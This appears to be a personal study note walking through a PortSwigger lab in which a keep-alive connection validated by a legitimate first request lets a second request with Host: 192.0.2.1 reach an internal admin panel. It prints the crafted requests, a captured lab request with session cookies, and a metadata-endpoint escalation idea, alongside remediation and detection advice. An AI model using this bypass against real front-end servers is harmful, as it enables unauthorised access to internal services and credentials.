# Lab: Host validation bypass via connection state attack

A PortSwigger Web Security Academy lab in which the front-end server validates the `Host` header properly — but only on the **first request of a keep-alive connection** — so a second request sent down the same socket inherits that approval and reaches an internal admin panel.

> [!warning] Authorized use only
> This attack reaches internal-only infrastructure through a trusted edge. Practise it on the PortSwigger lab or your own environment. Never run it against systems you do not own or have written authorization to test.

---

## Reference

- PortSwigger Lab:
  [https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack)

- Underlying research — *Browser-Powered Desync Attacks: A New Frontier in HTTP Request Smuggling*, James Kettle:
  [https://portswigger.net/research/browser-powered-desync-attacks](https://portswigger.net/research/browser-powered-desync-attacks)

> [!note] Tooling requirement
> The lab states that solving it requires features first released in **Burp Suite 2022.8.1** — specifically the Repeater tab-group send modes that let you push multiple requests down one connection.
> [https://portswigger.net/burp/releases/professional-community-2022-8-1](https://portswigger.net/burp/releases/professional-community-2022-8-1)

---

## Objective

Exploit the connection-state assumption to reach the internal admin panel at `192.0.2.1/admin`, then delete the user `carlos`.

---

## Vulnerability Overview

This is a **routing-based SSRF** in the same family as [[Routing-Based-SSRF]], but with the naive attack closed off. Send a single request with `Host: 192.0.2.1` and the front-end simply redirects you to the homepage — validation works.

The flaw is not in *whether* the front-end validates, but in **how often**:

- A client opens a keep-alive TCP connection and sends request #1.
- The front-end validates request #1's `Host`, decides the connection is legitimate, and caches that decision **per connection**.
- Requests #2, #3, … arriving on the same socket are treated as already-vetted and forwarded **without re-checking the `Host` header**.

So the attack is: make the *first* request boring and legitimate, and hide the malicious `Host` in the *second*.

```text
Connection opened
  ├─ Request 1:  Host: YOUR-LAB-ID.h1-web-security-academy.net   → validated, allowed
  └─ Request 2:  Host: 192.0.2.1                               → not re-validated, routed internally
```

> [!note] Why this is a *state* bug, not a parsing bug
> [[SSRF-via-Flawed-Request-Parsing]] and [[Web-Cache-Poisoning-via-Ambiguous-Requests]] exploit two servers **disagreeing about one request**. This lab exploits one server **remembering a decision across many requests**. Both are ambiguity bugs, but the ambiguity here lives in time rather than in bytes — which is exactly why a browser, which reuses connections aggressively, can be turned into the delivery mechanism (the "browser-powered desync" research above).

---

## Root Cause

- The front-end performs `Host` validation **per connection** instead of **per request**.
- Keep-alive (HTTP/1.1's default) means one connection legitimately carries many unrelated requests, so per-connection state is an invalid abstraction for a per-request security decision.
- Internal services are reachable from the front-end by private address (`192.0.2.1`), and the front-end routes on the client-supplied `Host` value.
- The internal admin panel has **no independent authentication** — it relies entirely on being unreachable from outside, which is exactly the assumption the bug breaks.

---

## Exploitation Steps

### Step 1 — Confirm the naive attack is blocked

Send `GET /` to Repeater, then change the path to `/admin` and the `Host` header to `192.0.2.1`:

```http
GET /admin HTTP/1.1
Host: 192.0.2.1
```

You are simply **redirected to the homepage**. Validation is working — for this single request.

### Step 2 — Build a two-request group

1. Duplicate the Repeater tab, then add **both tabs to a new group**.
2. On the **first** tab, revert it to a request that will pass validation:
   - Path back to `/`
   - `Host` back to `YOUR-LAB-ID.h1-web-security-academy.net`
3. Set the `Connection` header to `keep-alive` on the requests, so the socket stays open between them.
4. Using the drop-down next to **Send**, change the send mode to **Send group in sequence (single connection)**.

The first tab is the key that opens the door; the second tab is the payload that walks through it.

### Step 3 — Send the sequence and read the second response

With the second tab still holding `GET /admin` and `Host: 192.0.2.1`, send the group. The **second** response now contains the admin panel rather than a redirect.

Study that response and record three things from the user-deletion form:

| Detail | Value in this lab |
| --- | --- |
| Form `action` attribute | `/admin/delete` |
| Input `name` | `username` |
| Anti-CSRF token | `csrf` — unique per session, read it from the response |

### Step 4 — Replicate the form submission on the second tab

Rebuild the second tab as the `POST` the form would issue. The shape given by the lab solution:

```http
POST /admin/delete HTTP/1.1
Host: 192.0.2.1
Cookie: _lab=YOUR-LAB-COOKIE; session=YOUR-SESSION-COOKIE
Content-Type: x-www-form-urlencoded
Content-Length: CORRECT

csrf=YOUR-CSRF-TOKEN&username=carlos
```

> [!warning] Get `Content-Length` right
> Repeater will not recalculate the body length for you when the request is edited inside a group send. A wrong `Content-Length` either truncates the body — so `username` never arrives — or leaves the connection waiting for bytes that never come, which stalls the sequence and destroys the very connection reuse the attack depends on.

### Step 5 — Send the group again

Send both requests in sequence down a single connection. The first request re-establishes the front-end's "this connection is fine" state; the second deletes `carlos`, and the lab is solved.

---

## Captured Request

The `POST /admin/delete` that solved this lab, captured verbatim from the proxy. Note `Host: 192.0.2.1` alongside a `Referer` pointing at the public lab hostname — the giveaway that this request rode in on a connection opened for a different host.

```http
POST /admin/delete HTTP/1.1
Host: 192.0.2.1
Cookie: session=xL5s5ECMdWMjuaNv84Ac3ZwQ9Ycn179U; _lab=46%7cMCwCFCHeACzYW7cTMaSYzDRXaoXEvPddAhRpzv37HnQnSr3UXKj5dBrgmymKZ2bYQTIxrj823DMDAr18Nbv%2bfbzLV5EifzXH9lRNWpJTYvHDEB6WNS%2b2VBho4lLO4qz78RYMXeduSQuU3Z8ycH8V2Wzl3W17318jkAtZdZ4G%2fRrIQ7Yy22I%3d
Sec-Ch-Ua: "Chromium";v="129", "Not=A?Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0aac0017030b3a0b83e15f1c001900d1.h1-web-security-academy.net/product?productId=1
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

csrf=ASgGi0s83MIofbRsQNLrGWI4d4LNWmWh&username=carlos
```

> [!tip] Force HTTP/1.1
> Connection-state attacks are an HTTP/1.1 keep-alive concept. If the browser negotiated HTTP/2, the captured request will read `HTTP/2` and there will be no `Connection` header to set. In Burp, disable HTTP/2 for the target (or use Repeater's protocol selector) so you are working with real connection reuse. The lab hostname here is on the `h1-` prefixed domain, which is PortSwigger's HTTP/1-only lab infrastructure.

---

## Impact

| Dimension | Outcome |
| --- | --- |
| Confidentiality | Unauthenticated read access to an internal admin interface and anything else the front-end can route to |
| Integrity | Arbitrary administrative actions — here, deleting users; elsewhere, changing roles or configuration |
| Scope | Every service reachable from the front-end's network position: internal apps, management ports, cloud metadata endpoints |
| Escalation | Cloud metadata (`169.254.169.254`) yields IAM credentials; internal service enumeration follows the same pattern |
| Bypasses | Network segmentation, IP allowlists, and any control that assumes "internal-only means unreachable" |
| Detectability | Poor by default — the malicious request rides a connection the edge already blessed, so per-request edge logging may not flag it |

The severity comes from the trust asymmetry: the front-end is inside the perimeter, so anything it will forward, the attacker can reach.

---

## Remediation

1. **Validate every request, not every connection.** `Host` validation must be a per-request check with no cached per-connection verdict. This is the actual fix.
2. **Never route on a client-supplied header.** Determine the back-end from server-side configuration — the TLS SNI value, the listening socket, or an explicit route table — rather than from `Host`.
3. **Reject unknown authorities at the edge.** Maintain an allowlist of valid `host:port` values and return `400` for anything else, per [RFC 9110 §7.2](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-port).
4. **Refuse to forward requests targeting private address space.** The front-end should never proxy to `127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16` or `169.254.0.0/16` on the basis of a client-supplied host.
5. **Authenticate internal services independently.** Network position is not authentication. The admin panel in this lab falls the moment one routing assumption breaks; a real credential check would have held.
6. **Consider disabling connection reuse to the back-end** where it is not needed. A fresh connection per forwarded request removes the shared state this attack depends on, at a throughput cost.
7. **Normalise before validating.** Strip whitespace, reject duplicate `Host` headers, and reject absolute-form request lines — the parsing-level siblings of this bug, covered in [[SSRF-via-Flawed-Request-Parsing]].

---

## Detection & Blue-Team

- **Log `Host` per request, not per connection.** If the edge only records the first request's host for a connection, this attack is invisible in your logs by construction. Fix the logging before you go looking for the attack.
- **Alert when the `Host` value changes mid-connection.** Legitimate keep-alive reuse from a browser targets one origin; a connection whose requests address two different authorities is anomalous.
- **Alert on any `Host` containing a private or link-local IP** arriving from the internet.
- **Cross-check `Host` against `Referer` and TLS SNI.** In the captured request above, `Host: 192.0.2.1` with a `Referer` on the public lab domain and an SNI for that same public domain is a three-way contradiction no legitimate client produces.
- **Watch internal service logs for requests whose source is the front-end but whose session originated externally** — the internal panel sees traffic it should never see.
- **Monitor for admin actions with no corresponding admin authentication event.** Here, `carlos` is deleted without anyone logging in as an administrator.

---

## Key Takeaway

> Per-connection validation is not validation. HTTP/1.1 keep-alive means one connection carries many unrelated requests, so any security decision cached against the connection is a decision the attacker gets to reuse for free.

---

## References

- PortSwigger Lab — Host validation bypass via connection state attack: [https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack)
- James Kettle — Browser-Powered Desync Attacks: [https://portswigger.net/research/browser-powered-desync-attacks](https://portswigger.net/research/browser-powered-desync-attacks)
- PortSwigger — Exploiting the HTTP Host header: [https://portswigger.net/web-security/host-header/exploiting](https://portswigger.net/web-security/host-header/exploiting)
- Burp Suite documentation — sending a group of requests: [https://portswigger.net/burp/documentation/desktop/tools/repeater/send-group](https://portswigger.net/burp/documentation/desktop/tools/repeater/send-group)
- RFC 9112 — HTTP/1.1 message syntax, persistent connections: [https://www.rfc-editor.org/rfc/rfc9112.html](https://www.rfc-editor.org/rfc/rfc9112.html)
- RFC 9110 §7.2 — Host and `:authority`: [https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-port](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-port)

---

## Related
- [[HTTP-Host-Header-Attacks]] — parent note on trusting the `Host` header.
- [[Routing-Based-SSRF]] — the same internal-admin-panel objective, without the connection-state twist.
- [[SSRF-via-Flawed-Request-Parsing]] — the parsing-level sibling: ambiguity within a single request.
- [[Web-Cache-Poisoning-via-Ambiguous-Requests]] — front-end/back-end disagreement turned into a stored attack.
- [[Host-Header-Authentication-Bypass]] — reaching restricted paths by spoofing the host.
- [[HTTP-Request-Smuggling]] — the desync family this connection-state research grew out of.
- [[Server-Side-Request-Forgery]] — the general SSRF technique and its internal-target catalogue.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — internal addresses and metadata endpoints worth trying as `Host`.
- [[Burp-Suite]] — the Repeater tab-group send modes this lab depends on.
